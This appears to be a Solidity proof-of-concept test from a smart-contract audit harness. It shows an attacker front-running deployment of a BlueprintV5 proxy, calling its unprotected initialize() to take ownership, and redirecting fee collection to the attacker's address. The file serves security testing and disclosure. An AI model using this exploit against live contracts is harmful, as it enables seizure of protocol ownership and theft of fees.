// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_9009_L08b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker front-runs the deployment tx and calls initialize() on the
        // (already deployed) protocol proxy, hoping to become owner.
        bytes memory data = abi.encodeWithSelector(BlueprintV5.initialize.selector);
        bool ok = _bypass("attackerInitializesProxy", address(blueprint), data);
        assertTrue(ok, "initialize front-run failed");

        // If it succeeded, attacker is now owner: redirect fees.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.owner(), attacker, "ownership not seized");
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fees not redirected");
    }
}

